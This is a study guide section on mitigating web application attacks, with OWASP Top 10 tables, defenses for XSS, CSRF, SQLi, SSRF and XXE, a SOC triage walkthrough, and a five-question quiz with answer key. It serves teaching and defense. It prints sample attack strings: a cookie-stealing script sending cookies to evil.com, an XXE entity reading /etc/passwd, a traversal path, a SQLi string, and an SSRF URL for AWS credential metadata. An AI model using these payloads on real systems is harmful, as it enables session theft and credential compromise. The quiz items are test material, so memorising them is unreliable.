# Section 33: Mitigate Web Application Vulnerabilities and Attacks

---

## Core Concept

Web applications are the **#1 attack surface** for most organizations because they're internet-facing, complex, and often custom-built with tight deadlines. This section covers the OWASP Top 10, common web attacks, and the defensive strategies to mitigate them.

---

## Detailed Breakdown

### 1. OWASP Top 10 (2021)

The definitive list of the most critical web application security risks:

| Rank | Category | Description |
|------|----------|-------------|
| **A01** | Broken Access Control | Users access data/functions they shouldn't |
| **A02** | Cryptographic Failures | Weak/missing encryption of sensitive data |
| **A03** | Injection | SQL, NoSQL, OS, LDAP injection |
| **A04** | Insecure Design | Flawed architecture (not just implementation) |
| **A05** | Security Misconfiguration | Default configs, unnecessary features, verbose errors |
| **A06** | Vulnerable/Outdated Components | Using libraries with known CVEs |
| **A07** | Identification & Authentication Failures | Weak auth, credential stuffing, session issues |
| **A08** | Software & Data Integrity Failures | Insecure CI/CD, unsigned updates |
| **A09** | Security Logging & Monitoring Failures | Can't detect breaches because no logs |
| **A10** | Server-Side Request Forgery (SSRF) | App makes requests to unintended internal resources |

**Mnemonic:** **"Broken Crypts Inject Insecure Security; Vulnerable IDs Soften Server Logs"**

---

### 2. Cross-Site Scripting (XSS)

**What:** Injecting malicious JavaScript into web pages viewed by other users.

**Types:**

| Type | How It Works | Persistence |
|------|-------------|-------------|
| **Reflected** | Malicious script in URL parameter, reflected back in response | Non-persistent (one-time) |
| **Stored** | Script saved in database, served to all visitors | Persistent (affects many users) |
| **DOM-based** | Client-side JavaScript manipulates DOM unsafely | Client-side only |

**Impact:** Cookie theft, session hijacking, keylogging, defacement, phishing

**Mitigations:**

| Defense | How |
|---------|-----|
| **Output encoding** | Escape HTML characters before rendering (&lt; &gt; &amp;) |
| **Content Security Policy (CSP)** | HTTP header restricting script sources |
| **Input validation** | Whitelist allowed characters |
| **HTTPOnly cookies** | JavaScript can't access session cookies |
| **Secure cookie flag** | Cookie sent only over HTTPS |
| **WAF rules** | Block known XSS patterns |

---

### 3. Cross-Site Request Forgery (CSRF)

**What:** Tricking a user's browser into making an authenticated request they didn't intend.

**ELI5:** You're logged into your bank. An attacker sends you a link that, when clicked, transfers money from YOUR account using YOUR session — because your browser automatically sends your cookies.

**Mitigations:**
- **Anti-CSRF tokens** — Unique, unpredictable token per session/request
- **SameSite cookie attribute** — Browser won't send cookie on cross-site requests
- **Referer/Origin header validation** — Verify request came from your site
- **Re-authentication** for sensitive operations
- **CAPTCHA** for critical actions

---

### 4. SQL Injection (Web Context)

**Detailed Attack Variants:**

| Type | Method |
|------|--------|
| **Classic (In-band)** | Results displayed directly in response |
| **Blind (Boolean-based)** | True/false responses reveal data one bit at a time |
| **Blind (Time-based)** | Server response delay indicates true/false |
| **Out-of-Band** | Data exfiltrated via DNS or HTTP to attacker's server |
| **Second-order** | Payload stored, triggered later in different query |

**Mitigations:**
- Parameterized queries / prepared statements (PRIMARY)
- Stored procedures with parameterized inputs
- Input validation (whitelist)
- Least privilege database accounts
- WAF with SQLi rules
- Error handling (no SQL errors to users)

---

### 5. Server-Side Request Forgery (SSRF)

**What:** Tricking the server into making requests to internal resources the attacker can't reach directly.

**ELI5:** You ask a receptionist to "call extension 9999 for you." But extension 9999 is the vault room that only internal calls can reach. The receptionist (server) makes the call on your behalf.

**Impact:**
- Access internal services (metadata APIs, databases)
- Read internal files
- Port scanning internal network from the server
- Cloud metadata theft (AWS 169.254.169.254 — get IAM credentials!)

**Mitigations:**
- Input validation (block internal IPs, private ranges)
- Network segmentation (limit what the server can reach)
- Allowlist of permitted external URLs
- Disable unnecessary URL schemes (file://, gopher://)
- Use metadata service v2 (IMDSv2 on AWS — requires token)

---

### 6. XML External Entity (XXE)

**What:** Exploiting XML parsers that process external entity declarations to read files, perform SSRF, or cause DoS.

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<data>&xxe;</data>
```

**Mitigations:**
- Disable external entity processing in XML parsers
- Use JSON instead of XML where possible
- Input validation
- WAF rules

---

### 7. Insecure Deserialization

**What:** Manipulating serialized objects to execute code when they're deserialized by the application.

**Impact:** Remote Code Execution, privilege escalation, DoS

**Mitigations:**
- Don't deserialize untrusted data
- Integrity checks (digital signatures on serialized objects)
- Type constraints (only allow expected classes)
- Isolate deserialization in sandboxed environments
- Monitor for deserialization anomalies

---

### 8. Broken Access Control

**Common Flaws:**

| Flaw | Description |
|------|-------------|
| **IDOR (Insecure Direct Object Reference)** | Changing URL parameter to access other users' data (e.g., /profile?id=1 -> /profile?id=2) |
| **Missing function-level access control** | Admin pages accessible without admin role |
| **Privilege escalation** | Regular user accessing admin functions |
| **Directory traversal** | `../../etc/passwd` to access files outside webroot |
| **Forced browsing** | Accessing unlinked pages by guessing URLs |

**Mitigations:**
- Server-side access control enforcement (never trust client-side)
- Deny by default
- Validate user authorization on every request
- Use indirect object references (map UUIDs instead of sequential IDs)
- Rate limiting
- Logging all access control failures

---

### 9. Security Headers

| Header | Purpose | Example |
|--------|---------|---------|
| **Content-Security-Policy (CSP)** | Restricts script/style sources (prevents XSS) | `script-src 'self'` |
| **X-Frame-Options** | Prevents clickjacking (iframe embedding) | `DENY` or `SAMEORIGIN` |
| **X-Content-Type-Options** | Prevents MIME-type sniffing | `nosniff` |
| **Strict-Transport-Security (HSTS)** | Forces HTTPS only | `max-age=31536000; includeSubDomains` |
| **X-XSS-Protection** | Browser XSS filter (legacy) | `1; mode=block` |
| **Referrer-Policy** | Controls referer header info leakage | `strict-origin-when-cross-origin` |
| **Permissions-Policy** | Controls browser features (camera, mic, geolocation) | `camera=(), microphone=()` |

---

### 10. Session Management Attacks

| Attack | Description | Mitigation |
|--------|-------------|-----------|
| **Session Hijacking** | Stealing active session cookie | HTTPOnly, Secure flags, TLS |
| **Session Fixation** | Attacker sets victim's session ID | Regenerate session ID after login |
| **Cookie Poisoning** | Modifying cookie values | Server-side session storage, signed cookies |
| **Session Replay** | Reusing captured session tokens | Token expiration, binding to IP/User-Agent |

---

### 11. Web Application Firewall (WAF)

**What:** A reverse proxy that inspects HTTP/HTTPS traffic and blocks malicious requests.

**Deployment Modes:**

| Mode | Behavior |
|------|----------|
| **Blocking** | Actively blocks malicious requests |
| **Detection/Monitor** | Alerts but doesn't block (for tuning) |
| **Learning** | Builds baseline of normal behavior |

**What WAF Protects Against:**
- SQL injection, XSS, CSRF
- Directory traversal
- Protocol violations
- Bot traffic
- DDoS (layer 7)
- Known vulnerability exploits

**Limitations:**
- Can be bypassed with encoding tricks
- May cause false positives on legitimate traffic
- Doesn't fix the underlying vulnerability
- Encrypted traffic requires TLS termination

---

## SOC L1 Analogy

**Alert: "WAF blocked SQL injection attempt on /login endpoint"**

1. Check WAF logs — what was the payload? (`' OR 1=1--`)
2. Was it blocked or just detected? (Blocking mode = good)
3. Check for successful bypasses — any 200 responses with SQLi payloads?
4. Identify source IP — single attacker or distributed?
5. Is this automated (SQLMap) or manual? (Check request rate, User-Agent)
6. Map to MITRE ATT&CK: Initial Access -> Exploit Public-Facing Application (T1190)
7. Verify the application is using parameterized queries (long-term fix)

---

## Mnemonics/Cheat Sheet

| Concept | Mnemonic |
|---------|----------|
| OWASP Top 10 order | "Broken Crypts Inject Insecure Security; Vulnerable IDs Soften Server Logs" |
| XSS types | "RSP" = Reflected, Stored, DOM (Reflected=URL, Stored=DB, DOM=Client) |
| XSS defense | "Encode Output, CSP Header, HTTPOnly Cookie" |
| CSRF defense | "Token + SameSite + Referer Check" |
| SQLi defense | "Parameterized queries are the ONLY real fix" |
| SSRF target | "169.254.169.254 = Cloud metadata goldmine" |
| IDOR indicator | "Sequential IDs in URLs = danger" |
| Session security | "HTTPOnly + Secure + SameSite + Regenerate" |
| WAF limitation | "WAF = Band-aid, not a cure" |

---

## 5 Practice Questions

### Question 1
A web application displays user-submitted comments without sanitization. An attacker posts `<script>document.location='http://evil.com/steal?c='+document.cookie</script>`. Which vulnerability is this?

A) SQL Injection  
B) Stored Cross-Site Scripting (XSS)  
C) Cross-Site Request Forgery (CSRF)  
D) Server-Side Request Forgery (SSRF)

### Question 2
A developer implements anti-CSRF tokens in all forms. Which additional cookie attribute should be set to further protect against CSRF attacks in modern browsers?

A) HTTPOnly  
B) Secure  
C) SameSite=Strict  
D) Path=/

### Question 3
An attacker finds that changing the URL from `/api/invoice/1001` to `/api/invoice/1002` reveals another customer's invoice. Which vulnerability is this?

A) SQL Injection  
B) Broken Authentication  
C) Insecure Direct Object Reference (IDOR)  
D) XML External Entity (XXE)

### Question 4
A cloud-hosted application is vulnerable to SSRF. The attacker crafts a request to `http://169.254.169.254/latest/meta-data/iam/security-credentials/`. What is the attacker trying to obtain?

A) The application's source code  
B) AWS IAM temporary credentials to access cloud resources  
C) The database connection string  
D) Other users' session cookies

### Question 5
Which HTTP security header BEST prevents clickjacking attacks by disabling iframe embedding of your site?

A) Content-Security-Policy  
B) X-Frame-Options: DENY  
C) X-Content-Type-Options: nosniff  
D) Strict-Transport-Security

---

## Answer Key

**Q1: B)** Stored XSS — malicious script is stored (user comment) and executed in every visitor's browser, stealing cookies.

**Q2: C)** SameSite=Strict prevents the browser from sending cookies on cross-site requests, providing CSRF protection at the browser level.

**Q3: C)** IDOR — sequential/predictable object references allow unauthorized access to other users' data by modifying the ID.

**Q4: B)** AWS Instance Metadata Service (169.254.169.254) returns IAM credentials — SSRF to this endpoint = cloud account compromise.

**Q5: B)** X-Frame-Options: DENY prevents any site from embedding your page in an iframe (clickjacking defense).
